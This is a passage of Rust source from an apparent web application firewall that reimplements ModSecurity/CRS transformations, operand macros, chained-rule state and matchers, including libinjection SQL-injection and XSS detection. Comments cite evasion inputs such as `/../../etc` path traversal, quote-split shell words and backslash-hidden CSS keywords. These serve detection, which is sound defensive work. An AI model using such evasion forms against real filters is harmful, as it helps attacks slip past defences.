            out.push(b'%');
        } else if b == b'+' {
            out.push(b' ');
        } else {
            out.push(b);
        }
        i += 1;
    }
    (out.as_slice() != input).then_some(out)
}

/// The named HTML entities `ModSecurity` implements, longest first so that
/// `&amp` is not read as `&am`.
const HTML_ENTITIES: [(&[u8], u8); 5] = [
    (b"quot", b'"'),
    (b"nbsp", 0xa0),
    (b"amp", b'&'),
    (b"lt", b'<'),
    (b"gt", b'>'),
];

/// `ModSecurity` `t:htmlEntityDecode`.
///
/// Handles `&#nn;`, `&#xhh;` and the five named entities `ModSecurity`
/// implements (`quot`, `amp`, `lt`, `gt`, `nbsp`), case-insensitively and with
/// the trailing semicolon optional.  A numeric entity above `U+00FF` keeps its
/// low byte, matching the byte-oriented upstream implementation.
fn html_entity_decode(input: &[u8]) -> Option<Vec<u8>> {
    if !contains_marker(input, b'&', b'&') {
        return None;
    }
    let mut out: Vec<u8> = Vec::with_capacity(input.len());
    let mut i = 0usize;
    while let Some(&b) = input.get(i) {
        if b != b'&' {
            out.push(b);
            i += 1;
            continue;
        }
        let mut cursor = i + 1;
        let mut value: Option<u8> = None;
        if input.get(cursor) == Some(&b'#') {
            cursor += 1;
            let hex = matches!(input.get(cursor), Some(b'x' | b'X'));
            if hex {
                cursor += 1;
            }
            let radix: u32 = if hex { 16 } else { 10 };
            let start = cursor;
            let mut number: u32 = 0;
            while let Some(digit) = input.get(cursor).copied().and_then(|c| char::from(c).to_digit(radix)) {
                number = number.saturating_mul(radix).saturating_add(digit);
                cursor += 1;
            }
            if cursor > start {
                // Keep the low byte, as the byte-oriented upstream does.
                #[allow(clippy::cast_possible_truncation)]
                let byte = (number & 0xff) as u8;
                value = Some(byte);
            }
        } else {
            for (name, byte) in HTML_ENTITIES {
                let end = cursor + name.len();
                if input
                    .get(cursor..end)
                    .is_some_and(|candidate| candidate.eq_ignore_ascii_case(name))
                {
                    value = Some(byte);
                    cursor = end;
                    break;
                }
            }
        }
        if let Some(byte) = value {
            out.push(byte);
            if input.get(cursor) == Some(&b';') {
                cursor += 1;
            }
            i = cursor;
        } else {
            out.push(b);
            i += 1;
        }
    }
    (out.as_slice() != input).then_some(out)
}

/// `ModSecurity` `t:jsDecode`: JavaScript escape sequences.
///
/// `\uHHHH` keeps the low byte with the same full-width ASCII fold as
/// `t:urlDecodeUni`; `\xHH` and `\OOO` decode; the single-character escapes
/// `\a \b \f \n \r \t \v` become their control character; any other `\C` drops
/// the backslash, which is exactly how an attacker hides a keyword.
fn js_decode(input: &[u8]) -> Option<Vec<u8>> {
    if !contains_marker(input, b'\\', b'\\') {
        return None;
    }
    let mut out: Vec<u8> = Vec::with_capacity(input.len());
    let mut i = 0usize;
    while let Some(&b) = input.get(i) {
        if b != b'\\' {
            out.push(b);
            i += 1;
            continue;
        }
        let next = input.get(i + 1).copied();
        if next == Some(b'u')
            && let (Some(h3), Some(h2), Some(h1), Some(h0)) = (
                input.get(i + 2).copied(),
                input.get(i + 3).copied(),
                input.get(i + 4).copied(),
                input.get(i + 5).copied(),
            )
            && hex_value(h3).is_some()
            && hex_value(h2).is_some()
            && let (Some(hi), Some(lo)) = (hex_value(h1), hex_value(h0))
        {
            let mut byte = hi * 16 + lo;
            if byte > 0x00 && byte < 0x5f && h3.eq_ignore_ascii_case(&b'f') && h2.eq_ignore_ascii_case(&b'f') {
                byte += 0x20;
            }
            out.push(byte);
            i += 6;
            continue;
        }
        if next == Some(b'x')
            && let (Some(hi), Some(lo)) = (
                input.get(i + 2).copied().and_then(hex_value),
                input.get(i + 3).copied().and_then(hex_value),
            )
        {
            out.push(hi * 16 + lo);
            i += 4;
            continue;
        }
        if let Some(first) = next
            && (b'0'..=b'7').contains(&first)
        {
            let mut digits = 0usize;
            while digits < 3
                && let Some(&d) = input.get(i + 1 + digits)
                && (b'0'..=b'7').contains(&d)
            {
                digits += 1;
            }
            // Three digits only fit in one byte when the first is 0-3; upstream
            // drops the third rather than overflowing.
            if digits == 3 && first > b'3' {
                digits = 2;
            }
            let value = octal_value(input, i + 1, digits);
            out.push(value);
            i += 1 + digits;
            continue;
        }
        if let Some(c) = next {
            out.push(match c {
                b'a' => 0x07,
                b'b' => 0x08,
                b'f' => 0x0c,
                b'n' => b'\n',
                b'r' => b'\r',
                b't' => b'\t',
                b'v' => 0x0b,
                other => other,
            });
            i += 2;
        } else {
            // A trailing backslash escapes nothing and stands for itself.
            out.push(b);
            i += 1;
        }
    }
    (out.as_slice() != input).then_some(out)
}

/// `ModSecurity` `t:cssDecode`: CSS `\hhhhhh` escapes.
///
/// One to six hex digits after a backslash form an escape; the last two digits
/// give the byte, a four-or-more-digit escape whose leading digits are `ff`
/// folds full-width ASCII to its twin, and one following space is consumed.  A
/// backslash before anything else simply disappears, which is how `ex\pression`
/// hides a keyword.
fn css_decode(input: &[u8]) -> Option<Vec<u8>> {
    if !contains_marker(input, b'\\', b'\\') {
        return None;
    }
    let mut out: Vec<u8> = Vec::with_capacity(input.len());
    let mut i = 0usize;
    while let Some(&b) = input.get(i) {
        if b != b'\\' {
            out.push(b);
            i += 1;
            continue;
        }
        let start = i + 1;
        let mut digits = 0usize;
        while digits < 6 && input.get(start + digits).copied().and_then(hex_value).is_some() {
            digits += 1;
        }
        if digits == 0 {
            match input.get(start) {
                // A backslash-newline is a CSS line continuation: both go.
                Some(b'\n') => i = start + 1,
                Some(&other) => {
                    out.push(other);
                    i = start + 1;
                }
                None => {
                    out.push(b);
                    i = start;
                }
            }
            continue;
        }
        let value = if digits == 1 {
            input.get(start).copied().and_then(hex_value).unwrap_or(0)
        } else {
            let hi = input.get(start + digits - 2).copied().and_then(hex_value).unwrap_or(0);
            let lo = input.get(start + digits - 1).copied().and_then(hex_value).unwrap_or(0);
            hi * 16 + lo
        };
        // Full-width ASCII fold, on the two hex digits preceding the byte.
        let full_width = digits >= 4
            && value > 0x00
            && value < 0x5f
            && input
                .get(start + digits - 4)
                .is_some_and(|c| c.eq_ignore_ascii_case(&b'f'))
            && input
                .get(start + digits - 3)
                .is_some_and(|c| c.eq_ignore_ascii_case(&b'f'));
        out.push(if full_width { value + 0x20 } else { value });
        i = start + digits;
        if input.get(i) == Some(&b' ') {
            i += 1;
        }
    }
    (out.as_slice() != input).then_some(out)
}

/// `ModSecurity` `t:escapeSeqDecode`: ANSI C escape sequences.
fn escape_seq_decode(input: &[u8]) -> Option<Vec<u8>> {
    if !contains_marker(input, b'\\', b'\\') {
        return None;
    }
    let mut out: Vec<u8> = Vec::with_capacity(input.len());
    let mut i = 0usize;
    while let Some(&b) = input.get(i) {
        let Some(next) = input.get(i + 1).copied().filter(|_| b == b'\\') else {
            out.push(b);
            i += 1;
            continue;
        };
        let simple = match next {
            b'a' => Some(0x07),
            b'b' => Some(0x08),
            b'f' => Some(0x0c),
            b'n' => Some(b'\n'),
            b'r' => Some(b'\r'),
            b't' => Some(b'\t'),
            b'v' => Some(0x0b),
            b'\\' => Some(b'\\'),
            b'?' => Some(b'?'),
            b'\'' => Some(b'\''),
            b'"' => Some(b'"'),
            _ => None,
        };
        if let Some(c) = simple {
            out.push(c);
            i += 2;
            continue;
        }
        if next == b'x'
            && let (Some(hi), Some(lo)) = (
                input.get(i + 2).copied().and_then(hex_value),
                input.get(i + 3).copied().and_then(hex_value),
            )
        {
            out.push(hi * 16 + lo);
            i += 4;
            continue;
        }
        if (b'0'..=b'3').contains(&next) {
            let mut digits = 0usize;
            while digits < 3
                && let Some(&d) = input.get(i + 1 + digits)
                && (b'0'..=b'7').contains(&d)
            {
                digits += 1;
            }
            out.push(octal_value(input, i + 1, digits));
            i += 1 + digits;
            continue;
        }
        // Not an escape sequence: the backslash stands for itself.
        out.push(b);
        i += 1;
    }
    (out.as_slice() != input).then_some(out)
}

/// `ModSecurity` `t:utf8toUnicode`: rewrite each valid multi-byte UTF-8
/// sequence as `%uXXXX`, so that `t:urlDecodeUni` can then fold it.
///
/// Bytes that are not a valid sequence are copied through, as upstream does.
fn utf8_to_unicode(input: &[u8]) -> Option<Vec<u8>> {
    if input.is_ascii() {
        return None;
    }
    let mut out: Vec<u8> = Vec::with_capacity(input.len());
    let mut i = 0usize;
    while let Some(&b) = input.get(i) {
        let (len, seed) = if b & 0xe0 == 0xc0 {
            (2usize, u32::from(b & 0x1f))
        } else if b & 0xf0 == 0xe0 {
            (3, u32::from(b & 0x0f))
        } else if b & 0xf8 == 0xf0 {
            (4, u32::from(b & 0x07))
        } else {
            (0, 0)
        };
        let mut code = seed;
        let mut valid = len > 0;
        if valid {
            for offset in 1..len {
                match input.get(i + offset) {
                    Some(&cont) if cont & 0xc0 == 0x80 => code = (code << 6) | u32::from(cont & 0x3f),
                    _ => {
                        valid = false;
                        break;
                    }
                }
            }
        }
        if valid {
            out.extend_from_slice(format!("%u{code:04x}").as_bytes());
            i += len;
        } else {
            out.push(b);
            i += 1;
        }
    }
    (out.as_slice() != input).then_some(out)
}

/// `ModSecurity` `t:compressWhitespace`: runs of whitespace become one space.
fn compress_whitespace(input: &[u8]) -> Vec<u8> {
    let mut out: Vec<u8> = Vec::with_capacity(input.len());
    let mut in_space = false;
    for &b in input {
        if is_modsec_space(b) {
            if !in_space {
                out.push(b' ');
                in_space = true;
            }
        } else {
            in_space = false;
            out.push(b);
        }
    }
    out
}

/// `ModSecurity` `t:replaceComments`: each `/* ... */` becomes one space, and an
/// unterminated `/*` swallows the rest of the value.
fn replace_comments(input: &[u8]) -> Vec<u8> {
    let mut out: Vec<u8> = Vec::with_capacity(input.len());
    let mut i = 0usize;
    let mut in_comment = false;
    while let Some(&b) = input.get(i) {
        if in_comment {
            if b == b'*' && input.get(i + 1) == Some(&b'/') {
                in_comment = false;
                out.push(b' ');
                i += 2;
            } else {
                i += 1;
            }
        } else if b == b'/' && input.get(i + 1) == Some(&b'*') {
            in_comment = true;
            i += 2;
        } else {
            out.push(b);
            i += 1;
        }
    }
    if in_comment {
        out.push(b' ');
    }
    out
}

/// `ModSecurity` `t:removeCommentsChar`: delete comment markers without
/// touching what they surround.
fn remove_comments_char(input: &[u8]) -> Vec<u8> {
    let mut out: Vec<u8> = Vec::with_capacity(input.len());
    let mut i = 0usize;
    while let Some(&b) = input.get(i) {
        let two = |a: u8, c: u8| b == a && input.get(i + 1) == Some(&c);
        if two(b'/', b'*') || two(b'*', b'/') || two(b'-', b'-') {
            i += 2;
        } else if b == b'<' && input.get(i + 1..i + 4) == Some(b"!--".as_slice()) {
            i += 4;
        } else if b == b'#' {
            i += 1;
        } else {
            out.push(b);
            i += 1;
        }
    }
    out
}

/// `ModSecurity` `t:normalizePath` / `t:normalizePathWin`.
///
/// Implements the documented semantics — collapse repeated slashes, drop `.`
/// segments, resolve `..` against the preceding segment, and (for the `Win`
/// form) treat `\` as a separator.  A leading `..` on a relative path is kept:
/// there is no segment above it to cancel.  An absolute path cannot be walked
/// above its root, which is what stops `/../../etc` becoming `/etc` here while
/// upstream leaves it at the root.
fn normalize_path(input: &[u8], windows: bool) -> Option<Vec<u8>> {
    let separators = windows && contains_marker(input, b'\\', b'\\');
    if !separators && !contains_marker(input, b'.', b'/') {
        // Nothing to collapse and no reference to resolve.
        return None;
    }
    let source: Cow<'_, [u8]> = if separators {
        Cow::Owned(input.iter().map(|&b| if b == b'\\' { b'/' } else { b }).collect())
    } else {
        Cow::Borrowed(input)
    };
    let absolute = source.first() == Some(&b'/');
    let trailing = source.len() > 1 && source.last() == Some(&b'/');

    let mut segments: Vec<&[u8]> = Vec::new();
    for segment in source.split(|&b| b == b'/') {
        match segment {
            // Repeated separators and self-references contribute nothing.
            b"" | b"." => {}
            b".." => match segments.last() {
                Some(&last) if last != b".." => {
                    segments.pop();
                }
                _ => {
                    if !absolute {
                        segments.push(b"..");
                    }
                }
            },
            other => segments.push(other),
        }
    }

    let mut out: Vec<u8> = Vec::with_capacity(source.len());
    if absolute {
        out.push(b'/');
    }
    for (index, segment) in segments.iter().enumerate() {
        if index > 0 {
            out.push(b'/');
        }
        out.extend_from_slice(segment);
    }
    if trailing && !segments.is_empty() {
        out.push(b'/');
    }
    (out.as_slice() != input).then_some(out)
}

/// `ModSecurity` `t:cmdLine`: fold the shell-quoting tricks that let
/// `n"e"t` mean `net`.
///
/// The documented steps, in order: delete `\ " ' ^`, turn `,` and `;` into
/// spaces, collapse runs of whitespace into one space, delete a space before
/// `/` or `(`, and lower-case the rest.
fn cmd_line(input: &[u8]) -> Vec<u8> {
    let mut out: Vec<u8> = Vec::with_capacity(input.len());
    for &b in input {
        match b {
            // Shell quoting characters simply disappear: `n"e"t` is `net`.
            b'\\' | b'"' | b'\'' | b'^' => {}
            // `,` and `;` become spaces, and runs of whitespace collapse to one.
            b',' | b';' => {
                if out.last() != Some(&b' ') {
                    out.push(b' ');
                }
            }
            _ if is_modsec_space(b) => {
                if out.last() != Some(&b' ') {
                    out.push(b' ');
                }
            }
            b'/' | b'(' => {
                if out.last() == Some(&b' ') {
                    out.pop();
                }
                out.push(b);
            }
            other => out.push(other.to_ascii_lowercase()),
        }
    }
    out
}

/// `ModSecurity` `t:base64Decode`: decode the leading run of base64, stopping
/// at padding or at the first character outside the alphabet.
fn base64_decode(input: &[u8]) -> Vec<u8> {
    let mut out: Vec<u8> = Vec::with_capacity(input.len() / 4 * 3 + 3);
    let mut accumulator: u32 = 0;
    let mut bits = 0u32;
    for &b in input {
        let Some(value) = base64_value(b) else { break };
        accumulator = (accumulator << 6) | u32::from(value);
        bits += 6;
        if bits >= 8 {
            bits -= 8;
            #[allow(clippy::cast_possible_truncation)]
            out.push(((accumulator >> bits) & 0xff) as u8);
        }
    }
    out
}

/// Value of one base64 alphabet character; `None` for padding and anything else.
const fn base64_value(b: u8) -> Option<u8> {
    match b {
        b'A'..=b'Z' => Some(b - b'A'),
        b'a'..=b'z' => Some(b - b'a' + 26),
        b'0'..=b'9' => Some(b - b'0' + 52),
        b'+' => Some(62),
        b'/' => Some(63),
        _ => None,
    }
}

/// A rule's ordered `t:` chain.
///
/// `id` identifies the *step list*, not the rule: the shipped CRS declares 181
/// transformed conditions but only 39 distinct chains, and 70 of those
/// conditions are the same single `t:urlDecodeUni`.  Interning them lets one
/// request transform a surface once per chain instead of once per rule
/// ([`RequestView::transformed`]).
struct TransformChain {
    /// Index into the load's chain table, or [`Self::UNINTERNED`].
    id: u32,
    steps: Box<[Transform]>,
}

impl TransformChain {
    /// A chain built outside a load (unit tests): never memoised, because its
    /// id is not a table index.
    const UNINTERNED: u32 = u32::MAX;

    /// Resolve the names a rule declared, refusing the first one this engine
    /// cannot perform.
    fn parse_steps(position: &str, names: &[String]) -> Result<Vec<Transform>, RejectReason> {
        let mut steps = Vec::with_capacity(names.len());
        for name in names {
            let step = Transform::parse(name).ok_or_else(|| RejectReason::UnsupportedTransformation {
                position: position.to_owned(),
                name: name.clone(),
            })?;
            steps.push(step);
        }
        Ok(steps)
    }

    #[cfg(test)]
    fn compile(position: &str, names: &[String]) -> Result<Self, RejectReason> {
        Ok(Self {
            id: Self::UNINTERNED,
            steps: Self::parse_steps(position, names)?.into_boxed_slice(),
        })
    }

    /// `true` for a rule that declared no transformation (or only `t:none`).
    fn is_identity(&self) -> bool {
        self.steps.is_empty()
    }

    /// Run the chain.  `None` means the value came out unchanged, which is the
    /// answer for an empty chain and for the many chains that are no-ops on
    /// ordinary traffic (`t:urlDecodeUni` on a value with no escapes,
    /// `t:lowercase` on lower-case text), so the hot path allocates nothing.
    fn apply(&self, value: &str) -> Option<String> {
        let mut current: Option<Vec<u8>> = None;
        for step in &self.steps {
            let next = current
                .as_ref()
                .map_or_else(|| step.apply(value.as_bytes()), |buffer| step.apply(buffer));
            if let Some(next) = next {
                current = Some(next);
            }
        }
        let bytes = current?;
        // Byte-level transformations can produce sequences that are not valid
        // UTF-8 (`t:urlDecodeUni` on `%e4` is one byte of a truncated character).
        // The matchers work on `str`, so the same lossy conversion the request
        // body already goes through is applied here.
        let text = String::from_utf8_lossy(&bytes).into_owned();
        (text != value).then_some(text)
    }

    /// The value after every step that changed it, in chain order: what a
    /// `multiMatch` condition tests besides the value itself.
    ///
    /// `ModSecurity` runs the operator on the untransformed value and then
    /// again after each transformation that reports a change; a step that
    /// leaves the value alone does not trigger a test. A step that rewrites
    /// the bytes into the same text as the form before it (a no-op decode, or
    /// two invalid sequences that both read as U+FFFD) is not a change the
    /// operator could tell apart, so it is not listed either. The list
    /// therefore has at most one entry per step, and a chain of N steps costs
    /// at most N + 1 operator runs per value. The final form [`Self::apply`]
    /// computes is always among them: it is the last entry, or the value
    /// itself when the list is empty.
    ///
    /// Each form is converted to text the way [`Self::apply`] converts the
    /// final one; the next step still reads the bytes, so the chain itself is
    /// unchanged by being observed.
    fn stages(&self, value: &str) -> Vec<String> {
        let mut stages: Vec<String> = Vec::new();
        let mut current: Option<Vec<u8>> = None;
        for step in &self.steps {
            let next = current
                .as_ref()
                .map_or_else(|| step.apply(value.as_bytes()), |buffer| step.apply(buffer));
            let Some(next) = next else {
                continue;
            };
            let text = String::from_utf8_lossy(&next);
            if text != stages.last().map_or(value, String::as_str) {
                stages.push(text.into_owned());
            }
            current = Some(next);
        }
        stages
    }
}

// ── Operands ──────────────────────────────────────────────────────────────────

/// One piece of a `ModSecurity` operand after macro expansion.
#[derive(Debug)]
enum OperandPart {
    Lit(String),
    /// `%{TX.N}` — capture group `N` of the last capturing condition.
    Capture(u8),
    /// `%{REQUEST_HEADERS.HOST}` — the request's `Host` header.
    Host,
}

/// The right-hand side of a string comparison.
///
/// CRS chains compare a capture against another capture
/// (`SecRule TX:1 "@streq %{TX.2}"`, CRS-942130) or against a request header
/// (`SecRule TX:1 "!@endsWith %{request_headers.host}"`, CRS-943110).  Storing
/// the operand as parts keeps the overwhelmingly common literal case a single
/// borrow while making those two forms expressible instead of comparing
/// against the uninterpreted text `%{TX.2}`.
#[derive(Debug)]
struct Operand(Vec<OperandPart>);

impl Operand {
    /// Parse the CRS macro syntax.
    ///
    /// Returns `None` for a macro this engine cannot expand, so the rule is
    /// rejected at load time rather than silently comparing against a literal
    /// `%{...}` that no request will ever contain.
    fn parse(raw: &str) -> Option<Self> {
        let mut parts = Vec::new();
        let mut rest = raw;
        while let Some(start) = rest.find("%{") {
            let (before, from_macro) = rest.split_at(start);
            if !before.is_empty() {
                parts.push(OperandPart::Lit(before.to_owned()));
            }
            let body = from_macro.get(2..)?;
            let end = body.find('}')?;
            let (name, after) = body.split_at(end);
            parts.push(Self::macro_part(name)?);
            rest = after.get(1..)?;
        }
        if !rest.is_empty() || parts.is_empty() {
            parts.push(OperandPart::Lit(rest.to_owned()));
        }
        Some(Self(parts))
    }

    fn macro_part(name: &str) -> Option<OperandPart> {
        let lower = name.trim().to_ascii_lowercase();
        if let Some(index) = lower.strip_prefix("tx.") {
            return index.parse::<u8>().ok().map(OperandPart::Capture);
        }
        (lower == "request_headers.host").then_some(OperandPart::Host)
    }

    /// The whole operand when it is a single literal, for load-time checks.
    fn literal(&self) -> Option<&str> {
        match (self.0.len(), self.0.first()) {
            (1, Some(OperandPart::Lit(text))) => Some(text.as_str()),
            _ => None,
        }
    }

    /// Highest `%{TX.N}` index referenced, for load-time validation.
    fn max_capture(&self) -> Option<u8> {
        self.0
            .iter()
            .filter_map(|p| match p {
                OperandPart::Capture(n) => Some(*n),
                OperandPart::Lit(_) | OperandPart::Host => None,
            })
            .max()
    }

    /// Expand against the current chain state.  `None` when a referenced
    /// capture or header is absent, which makes the comparison fail rather
    /// than succeed against an empty string.
    fn resolve<'s>(&'s self, ctx: &RequestCtx, state: &ChainState<'_>) -> Option<Cow<'s, str>> {
        if let (1, Some(OperandPart::Lit(text))) = (self.0.len(), self.0.first()) {
            return Some(Cow::Borrowed(text.as_str()));
        }
        let mut out = String::new();
        for part in &self.0 {
            match part {
                OperandPart::Lit(text) => out.push_str(text),
                OperandPart::Capture(n) => out.push_str(state.captures.get(usize::from(*n))?),
                OperandPart::Host => out.push_str(ctx.headers.get("host")?),
            }
        }
        Some(Cow::Owned(out))
    }
}

// ── Chain evaluation state ────────────────────────────────────────────────────

/// Result of testing one value.
enum Outcome {
    Match,
    NoMatch,
    /// The comparison could not be made at all — a `%{...}` operand names
    /// something this request does not have.
    ///
    /// Distinct from `NoMatch` because negation must not turn it into a hit:
    /// `!@endsWith %{request_headers.host}` on a request with no `Host` header
    /// would otherwise fire on every such request.
    Unresolvable,
}

/// Carried between the conditions of one chained rule, for one request.
///
/// Both collections hold **transformed** values, as `ModSecurity` does: a
/// chain link reading `MATCHED_VARS` or `TX:N` sees the text its predecessor's
/// `t:` chain produced, not the bytes off the wire, and then applies its own
/// `t:` chain on top of that.
#[derive(Default)]
struct ChainState<'a> {
    /// The values the most recent condition matched — `ModSecurity`
    /// `MATCHED_VAR` / `MATCHED_VARS`.
    matched: Vec<Cow<'a, str>>,
    /// `tx:0`..`tx:N` from the most recent condition that declared `capture`;
    /// index 0 is the whole match, as in `ModSecurity`.
    captures: Vec<String>,
}

// ── Compiled rule ─────────────────────────────────────────────────────────────

enum CompiledMatcher {
    Regex(Regex),
    Contains(Operand),
    /// Case-sensitive exact comparison (`ModSecurity` `@streq` / `@eq`).
    Equals(Operand),
    /// `ModSecurity` `@beginsWith`.
    StartsWith(Operand),
    /// `ModSecurity` `@endsWith`.
    EndsWith(Operand),
    NotIn(Vec<String>),
    Gt(i64),
    Lt(i64),
    /// Aho-Corasick phrase set — backs `contains_any` (`@pm`) and
    /// `pm_from_file` (`@pmFromFile`).  Shared so several rules referencing
    /// the same wordlist compile the automaton once.
    MultiPattern(Arc<AhoCorasick>),
    /// libinjection SQL injection detection (CRS-942100 etc.)
    DetectSqli,
    /// libinjection XSS detection (CRS-941100 etc.)
    DetectXss,
    /// `not_in_policy` (B59): the value does not pass a request policy of
    /// `[owasp]` — upstream's `!@within %{tx.allowed_request_content_type}`
    /// (CRS-920420) and `%{tx.allowed_request_content_type_charset}`
    /// (CRS-920480), with prx-waf's refused list and transcoded charsets.
    NotInPolicy(PolicyMatcher),
}

/// A request policy a `not_in_policy` operand names.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum PolicyList {
    /// Media types: on the host's `defense_config.allowed_request_content_types`
    /// when it sets a valid one, `[owasp] allowed_request_content_types`
    /// otherwise, and not on `[owasp] refused_request_content_types`.
    ContentTypes,
    /// `charset` values: on `[owasp] allowed_request_content_type_charsets`,
    /// or a UTF-16 or UTF-32 name the structured-body scanner transcodes for
    /// the request's media type.
    Charsets,
}

impl PolicyList {
    /// The policy a `not_in_policy` operand names: upstream's `tx.` variable
    /// without `allowed_`.
    fn parse(operand: &str) -> Option<Self> {
        match operand {
            "request_content_type" => Some(Self::ContentTypes),
            "request_content_type_charset" => Some(Self::Charsets),
            _ => None,
        }
    }
}

/// The `[owasp]` request policy lists the `not_in_policy` rules read.
struct PolicyLists {
    allowed_types: Vec<String>,
    refused_types: Vec<String>,
    charsets: Vec<String>,
}

impl PolicyLists {
    fn of<A: AsRef<str>, R: AsRef<str>, C: AsRef<str>>(
        allowed_types: &[A],
        refused_types: &[R],
        charsets: &[C],
    ) -> Self {
        fn owned<S: AsRef<str>>(list: &[S]) -> Vec<String> {
            list.iter().map(|entry| entry.as_ref().to_owned()).collect()
        }
        Self {
            allowed_types: owned(allowed_types),
            refused_types: owned(refused_types),
            charsets: owned(charsets),
        }
    }

    /// The shipped defaults.
    fn shipped() -> Self {
        Self::of(
            &content_type_policy::DEFAULT_ALLOWED_REQUEST_CONTENT_TYPES,
            &content_type_policy::DEFAULT_REFUSED_REQUEST_CONTENT_TYPES,
            &content_type_policy::DEFAULT_ALLOWED_REQUEST_CONTENT_TYPE_CHARSETS,
        )
    }
}

/// The compiled `not_in_policy` operator: which policy, and the lists, the
/// shipped defaults until [`OWASPCheck::with_config`] installs the
/// configured ones.
struct PolicyMatcher {
    list: PolicyList,
    lists: Arc<PolicyLists>,
}

impl PolicyMatcher {
    fn new(list: PolicyList) -> Self {
        Self {
            list,
            lists: Arc::new(PolicyLists::shipped()),
        }
    }

    /// Whether `value` passes the policy that applies to `ctx`'s host.
    fn allows(&self, value: &str, ctx: &RequestCtx) -> bool {
        let lists = &*self.lists;
        match self.list {
            PolicyList::ContentTypes => {
                let allowed = host_content_types(ctx).unwrap_or(&lists.allowed_types);
                content_type_policy::media_type_passes(allowed, &lists.refused_types, value)
            }
            PolicyList::Charsets => {
                content_type_policy::charset_allowed(&lists.charsets, value)
                    || body_processors::transcodes_charset(ctx.headers.get("content-type").map(String::as_str), value)
            }
        }
    }
}

/// The host's own media-type list, when it sets one and the list is valid.
/// An invalid list is reported at ERROR (throttled, field name and host
/// only) and not used: the global list applies to that field alone.
fn host_content_types(ctx: &RequestCtx) -> Option<&[String]> {
    let list = ctx
        .host_config
        .defense_config
        .allowed_request_content_types
        .as_deref()?;
    match content_type_policy::check_media_ranges(list) {
        Ok(()) => Some(list),
        Err(error) => {
            report_invalid_host_content_types(ctx, error);
            None
        }
    }
}

/// Requests that met a host's invalid `allowed_request_content_types`.
static INVALID_HOST_CONTENT_TYPES: AtomicU64 = AtomicU64::new(0);

/// Seconds since [`POLICY_EPOCH`] of the last ERROR for an invalid host
/// list, or [`POLICY_NEVER_REPORTED`].
static INVALID_HOST_CONTENT_TYPES_LAST_REPORT: AtomicU64 = AtomicU64::new(POLICY_NEVER_REPORTED);

/// No ERROR for an invalid host list yet.
const POLICY_NEVER_REPORTED: u64 = u64::MAX;

/// At most one ERROR for an invalid host list per this many seconds.
const POLICY_REPORT_INTERVAL_SECS: u64 = 30;

/// Monotonic anchor for the report throttle.
static POLICY_EPOCH: LazyLock<Instant> = LazyLock::new(Instant::now);

/// Report a host's invalid `allowed_request_content_types`, at most once per
/// [`POLICY_REPORT_INTERVAL_SECS`]. Names the field, the problem and the
/// host, never an entry.
#[cold]
fn report_invalid_host_content_types(ctx: &RequestCtx, error: content_type_policy::PolicyListError) {
    let total = INVALID_HOST_CONTENT_TYPES
        .fetch_add(1, Ordering::Relaxed)
        .saturating_add(1);
    let now = POLICY_EPOCH.elapsed().as_secs();
    let last = INVALID_HOST_CONTENT_TYPES_LAST_REPORT.load(Ordering::Relaxed);
    if last != POLICY_NEVER_REPORTED && now.saturating_sub(last) < POLICY_REPORT_INTERVAL_SECS {
        return;
    }
    if INVALID_HOST_CONTENT_TYPES_LAST_REPORT
        .compare_exchange(last, now, Ordering::Relaxed, Ordering::Relaxed)
        .is_err()
    {
        return;
    }
    error!(
        requests = total,
        field = "allowed_request_content_types",
        host = %ctx.host,
        host_code = %ctx.host_config.code,
        "defense_config.allowed_request_content_types of this host is invalid ({error}); the global \
         owasp.allowed_request_content_types applies to this host (CRS-920420)"
    );
}

impl CompiledMatcher {
    /// Test one value, already transformed by the rule's `t:` chain.
    ///
    /// Nothing is decoded here: what a value looks like when a matcher sees it
    /// is decided by the surface's parser normalisation and by the rule's
    /// declared transformations, both of which have already run.  That is the
    /// whole point — CRS-920610 (`@contains #`, `t:none`, `REQUEST_URI_RAW`)
    /// and CRS-941181 (`@contains -->`, `t:urlDecodeUni`, `ARGS`) are the same
    /// operator on opposite requirements, and only the rule can say which.
    fn test(&self, value: &str, ctx: &RequestCtx, state: &ChainState<'_>) -> Outcome {
        let plain = |hit: bool| if hit { Outcome::Match } else { Outcome::NoMatch };
        macro_rules! operand {
            ($operand:expr) => {
                match $operand.resolve(ctx, state) {
                    Some(resolved) => resolved,
                    None => return Outcome::Unresolvable,
                }
            };
        }
        match self {
            Self::Regex(re) => plain(re.is_match(value)),
            Self::Contains(operand) => plain(value.contains(operand!(operand).as_ref())),
            Self::Equals(operand) => plain(value == operand!(operand).as_ref()),
            Self::StartsWith(operand) => plain(value.starts_with(operand!(operand).as_ref())),
            Self::EndsWith(operand) => plain(value.ends_with(operand!(operand).as_ref())),
            Self::NotIn(list) => plain(!list.iter().any(|allowed| allowed.eq_ignore_ascii_case(value))),
            Self::Gt(n) => plain(value.parse::<i64>().is_ok_and(|v| v > *n)),
            Self::Lt(n) => plain(value.parse::<i64>().is_ok_and(|v| v < *n)),
            Self::MultiPattern(ac) => plain(ac.is_match(value)),
            Self::DetectSqli => plain(libinjectionrs::detect_sqli(value.as_bytes()).is_injection()),
            Self::DetectXss => plain(libinjectionrs::detect_xss(value.as_bytes()).is_injection()),
            Self::NotInPolicy(policy) => plain(!policy.allows(value, ctx)),
        }
    }
}

/// Where a condition reads its values from.
#[derive(Debug, Clone, PartialEq, Eq)]
enum CondField {
    /// A request surface.
    Request(Field),
    /// `ModSecurity` `MATCHED_VAR` / `MATCHED_VARS`: the values the preceding
    /// condition matched.  Only meaningful inside a chain.
    MatchedValue,
    /// `ModSecurity` `TX:N`: capture group `N` of the last capturing condition.
    Capture(u8),
}

/// Resolve a condition's `field` name.
///
/// The two chain pseudo-fields are spelled apart from the request surfaces so
/// a rule file can never accidentally name one: `matched_value` and `tx:N`
/// contain no character sequence a `Surfaces` list can produce.
fn parse_cond_field(name: &str) -> Option<CondField> {
    if name == "matched_value" {
        return Some(CondField::MatchedValue);
    }
    if let Some(index) = name.strip_prefix("tx:") {
        return index.parse::<u8>().ok().map(CondField::Capture);
    }
    Field::parse(name).map(CondField::Request)
}

/// One condition of a rule: the head, or one link of its chain.
struct Condition {
    field: CondField,
    matcher: CompiledMatcher,
    /// `ModSecurity` `t:` chain for this condition, applied to every value
    /// before the matcher sees it.
    transform: TransformChain,
    /// `ModSecurity` `multiMatch`: test the matcher against the value itself
    /// and against its form after every [`Self::transform`] step that changed
    /// it ([`TransformChain::stages`]), instead of against the final form
    /// only. The condition holds for a value when any of those forms satisfies
    /// it.
    ///
    /// This is not a widening of the rule: it is how the rule was written.
    /// CRS-934100 decodes base64 in the middle of its chain, so the final form
